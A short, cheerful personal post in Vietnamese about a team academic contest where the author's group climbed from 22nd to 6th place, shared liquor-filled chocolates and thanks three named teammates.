Một trong những event học thuật vui nhất của mình, gấp 1000 lần mấy kỳ thi HSG nữa (có lẽ do mình ghét CP :v)

4 tiếng đầu bọn mình tụt xuống hạng 10, rồi hạng 22, lúc đó tưởng chấm hết rồi do thật sự không biết giải mấy bài này sao.

Nhưng sau 12h đột nhiên bọn mình bắt đầu được streak giải mấy bài >=350, trộm vía làm được thêm vài bài 100 nữa nên lên được hạng 6!!!

But that wasn't even the best part! Phần vui nhất là lúc bọn mình bắt đầu lấy đồ ăn ra ăn rồi chat chit với nhau. 

Lúc đó mình mang chocolate có rượu bên trong (khá nồng vị rượu <img src="./biting-fingernails.png" width="16" height="16"/>) nên hơi đầu độc mọi người xíu...

Thật sự rất vui khi Freshman lần này là làm nhóm, socialization is peak!

Special thanks to:
- Trần Nguyễn Hiếu Minh
- Lương Duy Quang
- Nguyễn Minh Dũng

Love ya'll!!!!